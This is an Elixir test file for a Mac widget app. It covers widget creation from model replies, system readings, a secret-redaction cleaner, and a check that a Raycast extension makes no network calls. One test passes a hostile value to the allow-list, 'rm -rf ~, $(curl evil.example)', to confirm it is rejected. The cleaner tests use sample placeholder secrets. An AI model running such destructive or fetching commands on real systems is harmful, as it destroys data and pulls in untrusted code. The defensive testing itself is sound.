defmodule Whittle.WidgetsTest do
  use ExUnit.Case
  alias Whittle.{Cleaner, Models, Readings, Talk, Widgets}

  setup do
    File.rm_rf!(Models.home())
    on_exit(fn -> File.rm_rf!(Models.home()) end)
  end

  describe "making" do
    test "fills empty slots in turn, or the one asked for" do
      assert {:ok, 1, ["battery", "disk"]} = Widgets.make("battery and disk")
      assert {:ok, 2, ["cpu"]} = Widgets.make("how busy is the processor")
      assert {:ok, 1, ["swap"]} = Widgets.make("am I swapping?", 1)
      assert {:error, _} = Widgets.make("swap", 5)
      Widgets.clear(1)
      assert %{template: "empty"} = Widgets.draw(1)
    end

    test "a model's reply can only name things on the list" do
      assert {:ok, ["battery"]} = Widgets.allowed("battery, rm -rf ~, $(curl evil.example)")
      assert {:error, "A widget can't show that." <> _} = Widgets.allowed("none")
      assert {:error, _} = Widgets.allowed("")
    end

    test "an edited file can't show anything else" do
      File.mkdir_p!(Models.home())
      File.write!(Path.join(Models.home(), "widgets.json"), ~s({"1": {"show": ["passwords"], "request": "x"}}))
      assert %{template: "empty"} = Widgets.draw(1)
    end
  end

  describe "drawing" do
    test "numbers become gauges, and anything with a list becomes a list" do
      read = fn
        "battery", _ -> {:numbers, %{title: "Battery", fraction: 0.5, value: "50%"}}
        "uptime", _ -> {:numbers, %{title: "Since restart", value: "3 h"}}
        "apps", _ -> {:list, [%{title: "Safari", value: "9%"}]}
      end

      Widgets.make("battery", 1)
      Widgets.make("battery and uptime", 2)
      Widgets.make("battery and apps", 3)
      assert %{template: "gauges", items: [_]} = Widgets.draw(1, read)
      assert %{template: "stats", items: [_, _]} = Widgets.draw(2, read)
      assert %{template: "list", items: [%{title: "Battery"}, %{title: "Safari"}]} = Widgets.draw(3, read)
    end

    test "a timer runs from when it was asked for" do
      Widgets.make("tea timer, 4 minutes")
      assert %{template: "timer", duration: 240_000, endsAt: ends} = Widgets.draw(1)
      assert_in_delta ends, System.os_time(:millisecond) + 240_000, 5000
    end
  end

  describe "reading" do
    test "battery" do
      run = fn _, _ -> "Now drawing from 'Battery Power'\n 12%; discharging" end
      assert {:numbers, %{value: "12%", fraction: 0.12, low: true}} = Readings.read("battery", [], run)
    end

    test "says so when something can't be read" do
      for name <- ~w(battery cpu memory swap disk uptime),
          do: assert({:numbers, %{value: "–"}} = Readings.read(name, [], fn _, _ -> "" end))

      for name <- ~w(apps services containers), do: assert({:list, []} = Readings.read(name, [], fn _, _ -> "" end))
      assert {:status, "Nothing playing", nil} = Readings.read("music", [], fn _, _ -> "" end)
    end

    test "volume and speakers" do
      assert {:numbers, %{value: "51%", fraction: 0.51}} =
               Readings.read("volume", [], fn _, _ -> "output volume:51, input volume:38, output muted:false" end)

      assert {:numbers, %{value: "Muted"}} = Readings.read("volume", [], fn _, _ -> "output volume:51, output muted:true" end)

      assert {:numbers, %{value: "–"}} =
               Readings.read("volume", [], fn _, _ -> "output volume:missing value, output muted:missing value" end)

      devices =
        ~s({"SPAudioDataType": [{"_items": [{"_name": "Mic"}, {"_name": "AirPods", "coreaudio_default_audio_output_device": "spaudio_yes"}]}]})

      assert {:numbers, %{value: "AirPods"}} = Readings.read("speakers", [], fn _, _ -> devices end)
      assert {:numbers, %{value: "–"}} = Readings.read("speakers", [], fn _, _ -> "" end)
      assert Readings.mentioned("volume of speakers and speakers used") == ["volume", "speakers"]
    end

    test "how is my Mac shows numbers" do
      assert Readings.mentioned("How is my Mac feeling?") == ~w(battery cpu memory disk)
      assert Readings.mentioned("what's taking up disk space") == ["folders"]
      assert Readings.mentioned("how much space is left") == ["disk"]
    end

    test "only connected devices" do
      json =
        ~s({"SPBluetoothDataType": [{"device_connected": [{"Mouse": {"device_batteryLevelMain": "15%"}}, {"Pods": {"device_batteryLevelLeft": "90%", "device_batteryLevelRight": "80%"}}, {"Pad": {}}], "device_not_connected": [{"Old": {"device_batteryLevelMain": "1%"}}]}]})

      assert {:list, devices} = Readings.read("devices", [], fn _, _ -> json end)

      assert [%{title: "Mouse", value: "15%", low: true}, %{title: "Pods", value: "80%"}, %{title: "Pad", value: "connected"}] =
               devices
    end

    test "VPNs and protections" do
      nc =
        "* (Disconnected)   AA5D-00 VPN (io.x) \"Tailscale Tunnel\"   [VPN:io.x]\n* (Connected)   9D VPN (y) \"Proton VPN\"  [VPN:y]\n"

      assert {:list, [%{title: "Tailscale Tunnel", value: "off"}, %{title: "Proton VPN", value: "on"}]} =
               Readings.read("vpn", [], fn _, _ -> nc end)

      run = fn program, _ ->
        if(program =~ "fdesetup",
          do: "FileVault is Off.",
          else: if(program =~ "csrutil", do: "System Integrity Protection status: enabled.", else: "")
        )
      end

      assert {:list, [%{value: "OFF", low: true}, %{value: "–"}, %{value: "on"}, %{value: "–"}]} =
               Readings.read("security", [], run)
    end

    test "folders are measured in the background, biggest first" do
      me = self()
      run = fn program, _ -> send(me, program) && "" end
      assert {:list, [%{title: "Measuring" <> _}]} = Readings.read("folders", [], run)
      assert_received "/usr/bin/perl"
      File.mkdir_p!(Models.home())
      File.write!(Path.join(Models.home(), "folders.txt"), "1048576\t#{Path.expand("~")}/.cache\n2097152\t/b\n")
      assert {:list, [%{title: "/b", value: "2.0 GB"}, %{title: "~/.cache", value: "1.0 GB"}]} = Readings.read("folders", [], run)
      refute_received "/usr/bin/perl"
    end

    test "ports, up and down" do
      run = fn _, _ -> "p1\ncbeam.smp\nn127.0.0.1:4000\np2\ncControlCe\nn*:5000\n" end
      assert {:list, [%{title: "beam.smp", value: ":4000"}]} = Readings.read("services", [], run)

      assert {:list, [%{low: false}, %{title: "Port 3000", value: "down", low: true}]} =
               Readings.read("services", [ports: [4000, 3000]], run)
    end

    test "Docker is only asked on this Mac" do
      me = self()

      run = fn _, args ->
        send(me, args)
        ""
      end

      Readings.read("containers", [], run)
      assert_received ["--host", "unix://" <> _ | _]
    end
  end

  describe "cleaning" do
    defp clean(text, judge \\ &ordinary/1), do: Cleaner.clean(text, judge)
    defp ordinary(asked), do: {:ok, Enum.map(asked, fn _ -> {"ordinary", 1.0} end)}

    test "hides secrets and keeps the rest" do
      for secret <- [
            "sk-proj-abcdefghijklmnop1234",
            "ghp_abcdefghijklmnopqrstuvwxyz0123456789",
            "AKIAIOSFODNN7EXAMPLE",
            "dana@example.com",
            "4111 1111 1111 1111",
            "+44 20 7946 0958",
            "203.0.113.9",
            "eyJhbGciOiJIUzI1.eyJzdWIiOiIxMjM0.abc"
          ] do
        %{text: text} = clean("before #{secret} after")
        assert text =~ ~r/^before \[\w+ 1\] after$/, "#{secret} gave #{text}"
      end
    end

    test "hides the value, not the name of the setting" do
      assert clean("DB_PASSWORD=hunter22").text == "DB_PASSWORD=[SECRET 1]"
      assert clean("postgres://app:s3cr3t@localhost/db").text == "postgres://app:[SECRET 1]@localhost/db"
      refute clean("-----BEGIN RSA PRIVATE KEY-----\nMIIE\n").text =~ "MIIE"
    end

    test "leaves ordinary text alone" do
      for text <- [
            "Version 1.20.5 took 12345678 ms on 2026-12-11",
            "def add(a, b), do: a + b",
            "see 127.0.0.1:4000",
            "order 4111 1111 1111 1112"
          ],
          do: assert(clean(text).text == text)
    end

    test "hides what the model says is private" do
      judge = fn asked ->
        {:ok, for({_, words} <- asked, do: if(words =~ "Dana", do: {"private", 0.7}, else: {"ordinary", 0.9}))}
      end

      assert %{text: "Hi [NAME 1], [NAME 2] left", hidden: %{"NAME" => 2}} = clean("Hi Dana Whitfield, Dana left", judge)
    end

    test "hides an unusual word when the model is unsure, but not an everyday one" do
      unsure = fn asked -> {:ok, Enum.map(asked, fn _ -> {"ordinary", 0.55} end)} end
      assert clean("The Zyntec build is late. Please wait", unsure).text == "The [NAME 1] build is late. Please wait"
    end

    test "labels survive a name that looks like one" do
      all = fn asked -> {:ok, Enum.map(asked, fn _ -> {"private", 1.0} end)} end
      assert clean("a@b.co and Email and c@d.co", all).text == "[EMAIL 1] and [NAME 1] and [EMAIL 2]"
    end

    test "says when names weren't checked" do
      assert %{text: "Hi Dana [EMAIL 1]", warning: "Names weren't checked" <> _} =
               clean("Hi Dana a@b.co", fn _ -> {:error, "x"} end)
    end
  end

  test "replies are kept to what the model is for" do
    assert {:ok, "🏃💨"} = Talk.check(%{"only" => "emoji", "name" => "emoji"}, "Sure! 🏃🏃💨")
    assert {:error, _} = Talk.check(%{"only" => "emoji", "name" => "emoji"}, "no")
    assert {:error, _} = Talk.check(%{"name" => "namer"}, String.duplicate("a", 200))
  end

  # The extension runs outside Whittle's sandbox, so it may only talk to Whittle.
  test "the Raycast extension has no way out" do
    for file <- Path.wildcard(Path.join(Models.priv(), "raycast/**/*.js")) do
      code = File.read!(file)

      # The one way out: opening a page on GitHub or Linear that someone chose, in their browser.
      code =
        if Path.basename(file) == "control.js",
          do: String.replace(code, "/^https:\\/\\/(github\\.com|linear\\.app)\\//.test(row.url) ? h(Action.OpenInBrowser", ""),
          else: code

      for [_, host] <- Regex.scan(~r{https?://([^/:"'`]+)}, code), do: assert(host == "127.0.0.1", "#{file} names #{host}")
      refute code =~ ~r/require\("(node:)?(https?|net|dns|tls|dgram)"\)|WebSocket|XMLHttpRequest|OpenInBrowser|\bAI\.ask/, file
    end
  end
end
